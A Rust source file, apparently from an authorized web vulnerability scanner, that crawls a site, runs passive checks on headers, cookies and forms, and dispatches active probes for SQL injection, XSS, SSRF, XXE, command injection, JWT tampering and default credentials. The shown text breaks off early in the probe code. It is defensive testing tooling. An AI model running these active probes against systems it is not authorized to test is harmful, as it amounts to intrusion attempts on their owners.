use std::{
    collections::{HashMap, HashSet, VecDeque},
    future::Future,
    net::IpAddr,
    time::Duration,
};

use anyhow::{bail, Context, Result};
use chrono::Utc;
use reqwest::{
    header::{HeaderMap, HeaderName, SET_COOKIE},
    redirect::Policy,
    Client, Method,
};
use scraper::{Html, Selector};
use serde::{Deserialize, Serialize};
use url::Url;

use crate::{
    config::AppConfig,
    rules::{Rule, RuleMode, RuleSet},
};

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanOptions {
    pub max_pages: usize,
    pub active_checks: bool,
    #[serde(default = "default_engine")]
    pub engine: String,
    // Never serialized in API responses — avoid leaking auth tokens
    #[serde(default, skip_serializing)]
    pub custom_headers: HashMap<String, String>,
}

#[derive(Clone, Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanRequest {
    pub target: String,
    pub max_pages: Option<usize>,
    pub active_checks: Option<bool>,
    pub engine: Option<String>,
    pub authorized: Option<bool>,
    pub engagement_id: Option<String>,
    pub customer_name: Option<String>,
    pub engagement_name: Option<String>,
    pub authorized_by: Option<String>,
    #[serde(default)]
    pub scope_hosts: Vec<String>,
    pub scope_notes: Option<String>,
    #[serde(default)]
    pub custom_headers: HashMap<String, String>,
}

#[derive(Clone, Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanProgressEvent {
    pub phase: String,
    pub percent: i32,
    pub pages_seen: usize,
    pub pages_total: usize,
    pub message: String,
}

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanReport {
    #[serde(skip_serializing_if = "Option::is_none")]
    pub scan_id: Option<String>,
    pub target: String,
    pub started_at: String,
    pub finished_at: String,
    pub options: ScanOptions,
    pub pages: Vec<ScannedPage>,
    pub findings: Vec<ScanFinding>,
}

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScannedPage {
    pub url: String,
    pub status: u16,
    pub title: String,
    pub links: usize,
    pub forms: usize,
}

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanFinding {
    pub id: String,
    pub title: String,
    pub severity: String,
    pub confidence: String,
    pub url: String,
    pub parameter: Option<String>,
    pub location: String,
    pub evidence: String,
    pub remediation: String,
    pub references: Vec<String>,
}

#[derive(Clone, Debug)]
struct PageSnapshot {
    url: Url,
    status: u16,
    headers: HeaderMap,
    body: String,
    title: String,
    links: usize,
    forms: Vec<FormSummary>,
    assets: Vec<String>,
}

#[derive(Clone, Debug)]
struct FormSummary {
    method: String,
    action: String,
    has_password: bool,
    has_csrf_token: bool,
}

pub async fn scan_target(
    target: &str,
    options: ScanOptions,
    rules: &RuleSet,
    config: &AppConfig,
) -> Result<ScanReport> {
    scan_target_with_progress(target, options, rules, config, |_| async {}).await
}

pub async fn scan_target_with_progress<F, Fut>(
    target: &str,
    options: ScanOptions,
    rules: &RuleSet,
    config: &AppConfig,
    mut on_progress: F,
) -> Result<ScanReport>
where
    F: FnMut(ScanProgressEvent) -> Fut,
    Fut: Future<Output = ()>,
{
    let start = Utc::now();
    let base_url = parse_target(target)?;
    validate_target_safety(&base_url, config).await?;

    // Build default headers from user-supplied custom headers (auth cookies, tokens, etc.)
    let mut default_headers = HeaderMap::new();
    for (name, value) in &options.custom_headers {
        if let (Ok(hname), Ok(hvalue)) = (
            HeaderName::from_bytes(name.as_bytes()),
            reqwest::header::HeaderValue::from_str(value),
        ) {
            default_headers.insert(hname, hvalue);
        }
    }

    let allow_private_targets = config.allow_private_targets;
    let client = Client::builder()
        .timeout(Duration::from_secs(config.timeout_secs))
        .redirect(Policy::custom(move |attempt| {
            if !allow_private_targets && is_blocked_target_url(attempt.url()) {
                attempt.stop()
            } else if attempt.previous().len() >= 5 {
                attempt.stop()
            } else {
                attempt.follow()
            }
        }))
        .user_agent("RuleScan/0.1 authorized-security-assessment")
        .default_headers(default_headers)
        .build()
        .context("failed to build HTTP client")?;

    let mut queue = VecDeque::from([base_url.clone()]);
    let mut visited = HashSet::new();
    let mut pages = Vec::new();
    let mut findings = Vec::new();
    let mut crawled_urls: Vec<Url> = Vec::new();
    let mut form_actions: Vec<Url> = Vec::new();
    let mut form_actions_seen: HashSet<String> = HashSet::new();
    on_progress(ScanProgressEvent {
        phase: "crawling".to_string(),
        percent: 1,
        pages_seen: 0,
        pages_total: options.max_pages,
        message: format!("Starting crawl for {base_url}"),
    })
    .await;

    const CRAWL_CONCURRENCY: usize = 8;
    let mut in_flight: tokio::task::JoinSet<anyhow::Result<PageSnapshot>> =
        tokio::task::JoinSet::new();

    // Seed initial concurrent slots
    while in_flight.len() < CRAWL_CONCURRENCY && pages.len() + in_flight.len() < options.max_pages {
        match queue.pop_front() {
            None => break,
            Some(url) => {
                let normalized = normalize_url(url);
                if visited.insert(normalized.clone()) {
                    let c = client.clone();
                    let mb = config.max_body_bytes;
                    in_flight.spawn(async move { fetch_page(&c, normalized, mb).await });
                }
            }
        }
    }

    while let Some(join_result) = in_flight.join_next().await {
        let result = match join_result {
            Ok(r) => r,
            Err(e) => {
                tracing::warn!(error = %e, "crawl task panicked");
                continue;
            }
        };

        let snapshot = match result {
            Err(error) if pages.is_empty() && in_flight.is_empty() => return Err(error),
            Err(error) => {
                tracing::warn!(error = %error, "skipping page");
                while in_flight.len() < CRAWL_CONCURRENCY
                    && pages.len() + in_flight.len() < options.max_pages
                {
                    match queue.pop_front() {
                        None => break,
                        Some(url) => {
                            let normalized = normalize_url(url);
                            if visited.insert(normalized.clone()) {
                                let c = client.clone();
                                let mb = config.max_body_bytes;
                                in_flight.spawn(async move { fetch_page(&c, normalized, mb).await });
                            }
                        }
                    }
                }
                continue;
            }
            Ok(snapshot) => snapshot,
        };

        findings.extend(evaluate_passive_rules(&snapshot, rules));

        // Collect POST form action URLs for stored-XSS / active form probing
        for form in &snapshot.forms {
            if form.method.eq_ignore_ascii_case("post") && !form.action.is_empty() {
                if let Ok(action_url) = snapshot.url.join(&form.action) {
                    if form_actions_seen.insert(action_url.to_string()) {
                        form_actions.push(action_url);
                    }
                }
            }
        }

        for link in discover_same_origin_links(&snapshot.body, &snapshot.url, &base_url) {
            if pages.len() + queue.len() + in_flight.len() >= options.max_pages {
                break;
            }
            if !visited.contains(&link) {
                queue.push_back(link);
            }
        }

        crawled_urls.push(snapshot.url.clone());
        pages.push(ScannedPage {
            url: snapshot.url.to_string(),
            status: snapshot.status,
            title: snapshot.title,
            links: snapshot.links,
            forms: snapshot.forms.len(),
        });

        let crawl_weight = if options.active_checks { 70 } else { 95 };
        let percent = (((pages.len() as f32 / options.max_pages.max(1) as f32)
            * crawl_weight as f32)
            .round() as i32)
            .clamp(1, crawl_weight);
        on_progress(ScanProgressEvent {
            phase: "crawling".to_string(),
            percent,
            pages_seen: pages.len(),
            pages_total: options.max_pages,
            message: format!(
                "Crawled {} of up to {} pages",
                pages.len(),
                options.max_pages
            ),
        })
        .await;

        // Fill more concurrent slots from queue
        while in_flight.len() < CRAWL_CONCURRENCY
            && pages.len() + in_flight.len() < options.max_pages
        {
            match queue.pop_front() {
                None => break,
                Some(url) => {
                    let normalized = normalize_url(url);
                    if visited.insert(normalized.clone()) {
                        let c = client.clone();
                        let mb = config.max_body_bytes;
                        in_flight.spawn(async move { fetch_page(&c, normalized, mb).await });
                    }
                }
            }
        }
    }

    if options.active_checks {
        on_progress(ScanProgressEvent {
            phase: "active_checks".to_string(),
            percent: 75,
            pages_seen: pages.len(),
            pages_total: options.max_pages,
            message: "Running active checks against crawled surface".to_string(),
        })
        .await;
        findings.extend(
            run_active_checks(
                &client,
                &base_url,
                &crawled_urls,
                &form_actions,
                rules,
                config.max_body_bytes,
            )
            .await,
        );
        on_progress(ScanProgressEvent {
            phase: "finalizing".to_string(),
            percent: 95,
            pages_seen: pages.len(),
            pages_total: options.max_pages,
            message: "Finalizing findings".to_string(),
        })
        .await;
    }

    findings.sort_by(|a, b| {
        severity_rank(&b.severity)
            .cmp(&severity_rank(&a.severity))
            .then_with(|| a.title.cmp(&b.title))
            .then_with(|| a.url.cmp(&b.url))
    });

    let finished = Utc::now();
    Ok(ScanReport {
        scan_id: None,
        target: base_url.to_string(),
        started_at: start.to_rfc3339(),
        finished_at: finished.to_rfc3339(),
        options,
        pages,
        findings,
    })
}

pub fn normalize_target(target: &str) -> Result<String> {
    Ok(parse_target(target)?.to_string())
}

pub async fn normalize_allowed_target(target: &str, config: &AppConfig) -> Result<String> {
    let url = parse_target(target)?;
    validate_target_safety(&url, config).await?;
    Ok(url.to_string())
}

fn default_engine() -> String {
    "rulescan".to_string()
}

fn parse_target(target: &str) -> Result<Url> {
    let url = Url::parse(target).with_context(|| format!("invalid target URL: {target}"))?;
    match url.scheme() {
        "http" | "https" => Ok(url),
        scheme => bail!("unsupported URL scheme: {scheme}. Use http or https"),
    }
}

async fn validate_target_safety(url: &Url, config: &AppConfig) -> Result<()> {
    if config.allow_private_targets {
        return Ok(());
    }

    if is_blocked_target_url(url) {
        bail!("target resolves to a private, loopback, link-local, multicast, or otherwise unsafe address; set RULESCAN_ALLOW_PRIVATE_TARGETS=true only for isolated internal labs");
    }

    let host = url.host_str().context("target URL must include a host")?;
    let port = url
        .port_or_known_default()
        .context("target URL must include a resolvable port")?;
    let addrs = tokio::net::lookup_host((host, port))
        .await
        .with_context(|| format!("failed to resolve target host: {host}"))?;

    for addr in addrs {
        if is_blocked_ip(addr.ip()) {
            bail!("target host resolves to blocked address {}", addr.ip());
        }
    }

    Ok(())
}

fn is_blocked_target_url(url: &Url) -> bool {
    let Some(host) = url.host_str() else {
        return true;
    };

    let lower = host.trim_end_matches('.').to_lowercase();
    if lower == "localhost"
        || lower.ends_with(".localhost")
        || lower == "local"
        || lower.ends_with(".local")
    {
        return true;
    }

    host.parse::<IpAddr>().is_ok_and(is_blocked_ip)
}

fn is_blocked_ip(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(ip) => {
            ip.is_private()
                || ip.is_loopback()
                || ip.is_link_local()
                || ip.is_unspecified()
                || ip.is_broadcast()
                || ip.is_multicast()
        }
        IpAddr::V6(ip) => {
            ip.is_loopback()
                || ip.is_unspecified()
                || ip.is_multicast()
                || is_unique_local_v6(ip)
                || is_unicast_link_local_v6(ip)
        }
    }
}

fn is_unique_local_v6(ip: std::net::Ipv6Addr) -> bool {
    (ip.segments()[0] & 0xfe00) == 0xfc00
}

fn is_unicast_link_local_v6(ip: std::net::Ipv6Addr) -> bool {
    (ip.segments()[0] & 0xffc0) == 0xfe80
}

async fn fetch_page(client: &Client, url: Url, max_body_bytes: usize) -> Result<PageSnapshot> {
    let response = client
        .get(url.clone())
        .send()
        .await
        .with_context(|| format!("request failed for {url}"))?;
    let status = response.status().as_u16();
    let headers = response.headers().clone();
    let bytes = response
        .bytes()
        .await
        .with_context(|| format!("failed to read response body for {url}"))?;
    let cap = bytes.len().min(max_body_bytes);
    let body = String::from_utf8_lossy(&bytes[..cap]).to_string();
    let (title, links, forms, assets) = inspect_html(&body, &url);

    Ok(PageSnapshot {
        url,
        status,
        headers,
        body,
        title,
        links,
        forms,
        assets,
    })
}

fn inspect_html(body: &str, base_url: &Url) -> (String, usize, Vec<FormSummary>, Vec<String>) {
    let document = Html::parse_document(body);
    let title_selector = Selector::parse("title").expect("valid selector");
    let link_selector = Selector::parse("a[href]").expect("valid selector");
    let form_selector = Selector::parse("form").expect("valid selector");
    let input_selector = Selector::parse("input").expect("valid selector");
    let script_selector = Selector::parse("script[src]").expect("valid selector");
    let stylesheet_selector = Selector::parse("link[href]").expect("valid selector");
    let image_selector = Selector::parse("img[src]").expect("valid selector");

    let title = document
        .select(&title_selector)
        .next()
        .map(|node| node.text().collect::<Vec<_>>().join(" ").trim().to_string())
        .filter(|value| !value.is_empty())
        .unwrap_or_else(|| "(untitled)".to_string());

    let links = document.select(&link_selector).count();

    let mut forms = Vec::new();
    for form in document.select(&form_selector) {
        let method = form.value().attr("method").unwrap_or("get").to_lowercase();
        let action = form.value().attr("action").unwrap_or("").to_string();
        let mut has_password = false;
        let mut has_csrf_token = false;

        for input in form.select(&input_selector) {
            let input_type = input.value().attr("type").unwrap_or("text").to_lowercase();
            let name = input.value().attr("name").unwrap_or("").to_lowercase();
            let id = input.value().attr("id").unwrap_or("").to_lowercase();
            has_password |= input_type == "password";
            has_csrf_token |= is_csrf_token_name(&name) || is_csrf_token_name(&id);
        }

        forms.push(FormSummary {
            method,
            action,
            has_password,
            has_csrf_token,
        });
    }

    let mut assets = Vec::new();
    for selector in [&script_selector, &stylesheet_selector, &image_selector] {
        for node in document.select(selector) {
            let attr = node
                .value()
                .attr("src")
                .or_else(|| node.value().attr("href"));
            if let Some(raw) = attr {
                if let Ok(resolved) = base_url.join(raw) {
                    assets.push(resolved.to_string());
                }
            }
        }
    }

    (title, links, forms, assets)
}

fn is_csrf_token_name(value: &str) -> bool {
    value.contains("csrf")
        || value.contains("_token")
        || value.contains("authenticity")
        || value.contains("requestverificationtoken")
}

fn discover_same_origin_links(body: &str, page_url: &Url, base_url: &Url) -> Vec<Url> {
    let document = Html::parse_document(body);
    let selector = Selector::parse("a[href]").expect("valid selector");
    let mut links = Vec::new();

    for node in document.select(&selector) {
        let Some(raw_href) = node.value().attr("href") else {
            continue;
        };
        let Ok(mut href) = page_url.join(raw_href) else {
            continue;
        };
        href.set_fragment(None);
        if same_origin(&href, base_url) {
            links.push(href);
        }
    }

    links
}

fn evaluate_passive_rules(page: &PageSnapshot, rules: &RuleSet) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    for rule in rules
        .rules
        .iter()
        .filter(|rule| rule.enabled && rule.mode == RuleMode::Passive)
    {
        match rule.check.as_str() {
            "missing_header" => check_missing_header(page, rule, &mut findings),
            "server_header" => check_header_disclosure(page, rule, "server", &mut findings),
            "powered_by_header" => {
                check_header_disclosure(page, rule, "x-powered-by", &mut findings)
            }
            "missing_cookie_flag" => check_cookie_flags(page, rule, &mut findings),
            "form_missing_csrf" => check_form_csrf(page, rule, &mut findings),
            "password_over_http" => check_password_over_http(page, rule, &mut findings),
            "mixed_content" => check_mixed_content(page, rule, &mut findings),
            "information_disclosure" => check_information_disclosure(page, rule, &mut findings),
            "directory_listing" => check_directory_listing(page, rule, &mut findings),
            "disclose_header" => {
                if let Some(header) = rule.params.get("header").and_then(|v| v.as_str()) {
                    check_header_disclosure(page, rule, header, &mut findings);
                }
            }
            "cors_wildcard" => check_cors_wildcard(page, rule, &mut findings),
            "session_in_url" => check_session_in_url(page, rule, &mut findings),
            "cache_no_store_missing" => check_cache_no_store(page, rule, &mut findings),
            "html_comment" => check_html_comment(page, rule, &mut findings),
            "private_ip_disclosure" => check_private_ip_disclosure(page, rule, &mut findings),
            "subdomain_takeover_detect" => {
                check_subdomain_takeover_passive(page, rule, &mut findings)
            }
            "jwt_storage_detect" => check_jwt_storage_detect(page, rule, &mut findings),
            "csp_unsafe" => check_csp_unsafe(page, rule, &mut findings),
            "sri_missing" => check_sri_missing(page, rule, &mut findings),
            "sourcemap_exposed" => check_sourcemap_exposed(page, rule, &mut findings),
            "debug_mode" => check_debug_mode(page, rule, &mut findings),
            "cors_null_passive" => check_cors_null_passive(page, rule, &mut findings),
            "email_disclosure" => check_email_disclosure(page, rule, &mut findings),
            "internal_path_disclosure" => check_internal_path_disclosure(page, rule, &mut findings),
            _ => {}
        }
    }

    findings
}

fn check_missing_header(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let Some(header) = rule.params.get("header").and_then(|value| value.as_str()) else {
        return;
    };
    let only_https = rule
        .params
        .get("onlyHttps")
        .and_then(|value| value.as_bool())
        .unwrap_or(false);
    if only_https && page.url.scheme() != "https" {
        return;
    }

    if header_value(&page.headers, header).is_none() {
        findings.push(finding(
            rule,
            &page.url,
            Some(header.to_string()),
            "response header",
            format!("Response does not include the {header} header."),
        ));
    }
}

fn check_header_disclosure(
    page: &PageSnapshot,
    rule: &Rule,
    header: &str,
    findings: &mut Vec<ScanFinding>,
) {
    if let Some(value) = header_value(&page.headers, header) {
        findings.push(finding(
            rule,
            &page.url,
            Some(header.to_string()),
            "response header",
            format!("{header}: {}", sample(&value, 160)),
        ));
    }
}

fn check_cookie_flags(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    for value in page.headers.get_all(SET_COOKIE).iter() {
        let Ok(cookie) = value.to_str() else {
            continue;
        };
        let lower = cookie.to_lowercase();
        let cookie_name = cookie.split('=').next().unwrap_or("cookie").trim();
        let mut missing = Vec::new();

        if !lower.contains("httponly") {
            missing.push("HttpOnly");
        }
        if page.url.scheme() == "https" && !lower.contains("secure") {
            missing.push("Secure");
        }
        if !lower.contains("samesite") {
            missing.push("SameSite");
        }

        if !missing.is_empty() {
            findings.push(finding(
                rule,
                &page.url,
                Some(cookie_name.to_string()),
                "set-cookie header",
                format!("Cookie {cookie_name} is missing {}.", missing.join(", ")),
            ));
        }
    }
}

fn check_form_csrf(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    // Skip if the page uses a global meta/JS-level CSRF token (Angular, Rails, Django SPA, etc.)
    let body_lower = page.body.to_lowercase();
    let has_global_csrf = body_lower.contains("name=\"csrf-token\"")
        || body_lower.contains("name=\"x-csrf-token\"")
        || body_lower.contains("csrfmiddlewaretoken")
        || body_lower.contains("ng-csrf");
    if has_global_csrf {
        return;
    }

    for form in &page.forms {
        if form.method.eq_ignore_ascii_case("post") && !form.has_csrf_token {
            findings.push(finding(
                rule,
                &page.url,
                Some(form.action.clone()),
                "html form",
                "POST form does not include an input whose name resembles a CSRF token."
                    .to_string(),
            ));
        }
    }
}

fn check_password_over_http(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    if page.url.scheme() != "http" {
        return;
    }

    for form in &page.forms {
        if form.has_password {
            findings.push(finding(
                rule,
                &page.url,
                Some(form.action.clone()),
                "html form",
                "Password input is present on an HTTP page.".to_string(),
            ));
        }
    }
}

fn check_mixed_content(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    if page.url.scheme() != "https" {
        return;
    }

    for asset in &page.assets {
        if asset.starts_with("http://") {
            findings.push(finding(
                rule,
                &page.url,
                Some(asset.clone()),
                "html asset",
                format!("HTTPS page references insecure asset {asset}."),
            ));
        }
    }
}

fn check_information_disclosure(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let lower_body = page.body.to_lowercase();
    let patterns = rule
        .params
        .get("patterns")
        .and_then(|value| value.as_array())
        .into_iter()
        .flatten()
        .filter_map(|value| value.as_str());

    for pattern in patterns {
        if let Some(index) = lower_body.find(&pattern.to_lowercase()) {
            let start = index.saturating_sub(50);
            let end = (index + pattern.len() + 80).min(page.body.len());
            findings.push(finding(
                rule,
                &page.url,
                Some(pattern.to_string()),
                "response body",
                sample(&page.body[start..end], 180),
            ));
            break;
        }
    }
}

fn check_directory_listing(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let lower = page.body.to_lowercase();
    let title = page.title.to_lowercase();
    if title.starts_with("index of /") || lower.contains("<title>index of /") {
        findings.push(finding(
            rule,
            &page.url,
            None,
            "response body",
            "Page looks like an auto-generated directory index.".to_string(),
        ));
    }
}

fn check_cors_wildcard(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let acao = match header_value(&page.headers, "access-control-allow-origin") {
        Some(v) => v,
        None => return,
    };
    if acao.trim() != "*" {
        return;
    }
    let with_creds = header_value(&page.headers, "access-control-allow-credentials")
        .map(|v| v.trim().eq_ignore_ascii_case("true"))
        .unwrap_or(false);
    let evidence = if with_creds {
        "Access-Control-Allow-Origin: * combined with Access-Control-Allow-Credentials: true — any origin can make credentialed cross-origin requests.".to_string()
    } else {
        "Access-Control-Allow-Origin: * — any origin may read this response.".to_string()
    };
    findings.push(finding(rule, &page.url, None, "response header", evidence));
}

fn check_session_in_url(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let session_names = [
        "sessionid",
        "jsessionid",
        "phpsessid",
        "aspsessionid",
        "cfid",
        "cftoken",
        "sid",
        "sessid",
        "session_id",
        "sesskey",
    ];
    for (key, _) in page.url.query_pairs() {
        let lower = key.to_lowercase();
        if session_names.iter().any(|s| lower.contains(s)) {
            findings.push(finding(
                rule,
                &page.url,
                Some(key.to_string()),
                "url query parameter",
                format!("Session identifier '{key}' transmitted in URL — visible in access logs, Referer headers, and browser history."),
            ));
            return;
        }
    }
}

fn check_cache_no_store(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let body_lower = page.body.to_lowercase();
    let sets_cookie = page.headers.get(SET_COOKIE).is_some();
    let has_sensitive = sets_cookie
        || page.forms.iter().any(|f| f.has_password)
        || body_lower.contains("logout")
        || body_lower.contains("log out")
        || body_lower.contains("sign out")
        || body_lower.contains("signout")
        || body_lower.contains("dashboard")
        || body_lower.contains("account settings")
        || body_lower.contains("my profile")
        || body_lower.contains("my account")
        || body_lower.contains("welcome back")
        || body_lower.contains("your orders")
        || body_lower.contains("your account")
        || body_lower.contains("invoice")
        || body_lower.contains("billing")
        || body_lower.contains("subscription")
        || body_lower.contains("payment")
        || body_lower.contains("transaction");
    if !has_sensitive {
        return;
    }
    let cc = header_value(&page.headers, "cache-control")
        .unwrap_or_default()
        .to_lowercase();
    if !cc.contains("no-store") && !cc.contains("private") {
        let evidence = if cc.is_empty() {
            "Cache-Control header absent on page with authenticated content.".to_string()
        } else {
            format!("Cache-Control: {cc} — does not include no-store or private.")
        };
        findings.push(finding(
            rule,
            &page.url,
            Some("cache-control".to_string()),
            "response header",
            evidence,
        ));
    }
}

fn check_html_comment(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let patterns: Vec<&str> = rule
        .params
        .get("patterns")
        .and_then(|v| v.as_array())
        .into_iter()
        .flatten()
        .filter_map(|v| v.as_str())
        .collect();
    if patterns.is_empty() {
        return;
    }
    let body = &page.body;
    let mut pos = 0;
    while let Some(rel_start) = body[pos..].find("<!--") {
        let abs_start = pos + rel_start;
        let search_from = abs_start + 4;
        if search_from >= body.len() {
            break;
        }
        if let Some(rel_end) = body[search_from..].find("-->") {
            let abs_end = search_from + rel_end + 3;
            let comment = &body[abs_start..abs_end];
            let lower = comment.to_lowercase();
            for pattern in &patterns {
                if lower.contains(&pattern.to_lowercase()) {
                    findings.push(finding(
                        rule,
                        &page.url,
                        Some((*pattern).to_string()),
                        "html comment",
                        sample(comment, 200),
                    ));
                    return;
                }
            }
            pos = abs_end;
        } else {
            break;
        }
    }
}

fn check_private_ip_disclosure(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    if let Some((ip, snippet)) = find_private_ip_in_body(&page.body) {
        findings.push(finding(rule, &page.url, Some(ip), "response body", snippet));
    }
}

fn find_private_ip_in_body(body: &str) -> Option<(String, String)> {
    // Split on everything that can't be part of an IPv4 address, giving us clean tokens
    for token in body.split(|c: char| c != '.' && !c.is_ascii_digit()) {
        if token.matches('.').count() != 3 || token.is_empty() {
            continue;
        }
        if let Ok(ip) = token.parse::<std::net::Ipv4Addr>() {
            let [a, b, ..] = ip.octets();
            let is_private = a == 10
                || (a == 172 && (16..=31).contains(&b))
                || (a == 192 && b == 168)
                || a == 127
                || (a == 169 && b == 254);
            if is_private {
                if let Some(pos) = body.find(token) {
                    let start = pos.saturating_sub(40);
                    let end = (pos + token.len() + 60).min(body.len());
                    return Some((token.to_string(), sample(&body[start..end], 140)));
                }
            }
        }
    }
    None
}

async fn run_active_checks(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    form_actions: &[Url],
    rules: &RuleSet,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let active_rules: Vec<&Rule> = rules
        .rules
        .iter()
        .filter(|rule| rule.enabled && rule.mode == RuleMode::Active)
        .collect();

    type CheckFuture<'a> =
        std::pin::Pin<Box<dyn std::future::Future<Output = Vec<ScanFinding>> + Send + 'a>>;

    let check_futs: Vec<CheckFuture<'_>> = active_rules
        .into_iter()
        .map(|rule| -> CheckFuture<'_> {
            match rule.check.as_str() {
                "well_known_exposure" => {
                    Box::pin(check_well_known_exposures(client, base_url, rule, max_body_bytes))
                }
                "robots_sensitive_paths" => Box::pin(async move {
                    check_robots(client, base_url, rule, max_body_bytes)
                        .await
                        .into_iter()
                        .collect()
                }),
                "security_txt" => Box::pin(async move {
                    check_security_txt(client, base_url, rule, max_body_bytes)
                        .await
                        .into_iter()
                        .collect()
                }),
                "http_method_probe" => Box::pin(check_http_methods(client, base_url, rule)),
                "cors_origin_reflect" => Box::pin(async move {
                    check_cors_reflect(client, base_url, rule)
                        .await
                        .into_iter()
                        .collect()
                }),
                "open_redirect_probe" => Box::pin(async move {
                    check_open_redirect(client, base_url, crawled_urls, rule)
                        .await
                        .into_iter()
                        .collect()
                }),
                "sql_error_probe" => Box::pin(check_sql_error_probe(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "reflected_xss_probe" => Box::pin(check_reflected_xss(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "path_traversal_probe" => Box::pin(check_path_traversal(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "ssrf_probe" => Box::pin(check_ssrf(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "xxe_probe" => Box::pin(check_xxe(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "idor_probe" => Box::pin(check_idor(client, crawled_urls, rule, max_body_bytes)),
                "rate_limit_probe" => {
                    Box::pin(check_rate_limiting(client, base_url, crawled_urls, rule))
                }
                "cmd_injection_probe" => Box::pin(check_cmd_injection(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "ssti_probe" => Box::pin(check_ssti(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "stored_xss_probe" => Box::pin(check_stored_xss(
                    client,
                    base_url,
                    crawled_urls,
                    form_actions,
                    rule,
                    max_body_bytes,
                )),
                "jwt_weak_probe" => Box::pin(check_jwt_weak(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "graphql_probe" => {
                    Box::pin(check_graphql(client, base_url, rule, max_body_bytes))
                }
                "backup_file_probe" => {
                    Box::pin(check_backup_files(client, base_url, rule, max_body_bytes))
                }
                "nosql_inject_probe" => Box::pin(check_nosql_inject(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "crlf_inject_probe" => {
                    Box::pin(check_crlf_inject(client, base_url, crawled_urls, rule))
                }
                "host_header_inject_probe" => Box::pin(check_host_header_inject(
                    client,
                    base_url,
                    rule,
                    max_body_bytes,
                )),
                "ssi_inject_probe" => Box::pin(check_ssi_inject(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "ldap_inject_probe" => Box::pin(check_ldap_inject(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "default_creds_probe" => {
                    Box::pin(check_default_creds(client, base_url, rule, max_body_bytes))
                }
                "el_inject_probe" => Box::pin(check_el_inject(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "cors_null_probe" => {
                    Box::pin(check_cors_null_active(client, base_url, crawled_urls, rule))
                }
                "verb_tamper_probe" => {
                    Box::pin(check_verb_tamper(client, base_url, crawled_urls, rule))
                }
                "file_upload_probe" => Box::pin(check_file_upload(
                    client,
                    base_url,
                    crawled_urls,
                    form_actions,
                    rule,
                    max_body_bytes,
                )),
                "prototype_pollution_probe" => Box::pin(check_prototype_pollution(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                "http_smuggling_probe" => Box::pin(check_http_smuggling(client, base_url, rule)),
                "path_auth_bypass_probe" => {
                    Box::pin(check_path_auth_bypass(client, base_url, rule, max_body_bytes))
                }
                "mass_assignment_probe" => Box::pin(check_mass_assignment(
                    client,
                    base_url,
                    crawled_urls,
                    form_actions,
                    rule,
                    max_body_bytes,
                )),
                "jwt_role_tamper_probe" => Box::pin(check_jwt_role_tamper(
                    client,
                    base_url,
                    crawled_urls,
                    rule,
                    max_body_bytes,
                )),
                _ => Box::pin(std::future::ready(vec![])),
            }
        })
        .collect();

    futures::future::join_all(check_futs)
        .await
        .into_iter()
        .flatten()
        .collect()
}



async fn check_well_known_exposures(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();
    let paths = rule
        .params
        .get("paths")
        .and_then(|value| value.as_array())
        .into_iter()
        .flatten()
        .filter_map(|value| value.as_str());

    for path in paths {
        let Ok(url) = base_url.join(path) else {
            continue;
        };
        let Ok(response) = client.get(url.clone()).send().await else {
            continue;
        };
        let status = response.status();
        let headers = response.headers().clone();
        let Ok(bytes) = response.bytes().await else {
            continue;
        };
        let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_string();

        if status.is_success() && exposure_signal(path, &body, &headers) {
            findings.push(finding(
                rule,
                &url,
                Some(path.to_string()),
                "active probe",
                format!(
                    "GET {path} returned {} and matched sensitive-file signatures.",
                    status.as_u16()
                ),
            ));
        }
    }

    findings
}

async fn check_robots(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Option<ScanFinding> {
    let url = base_url.join("/robots.txt").ok()?;
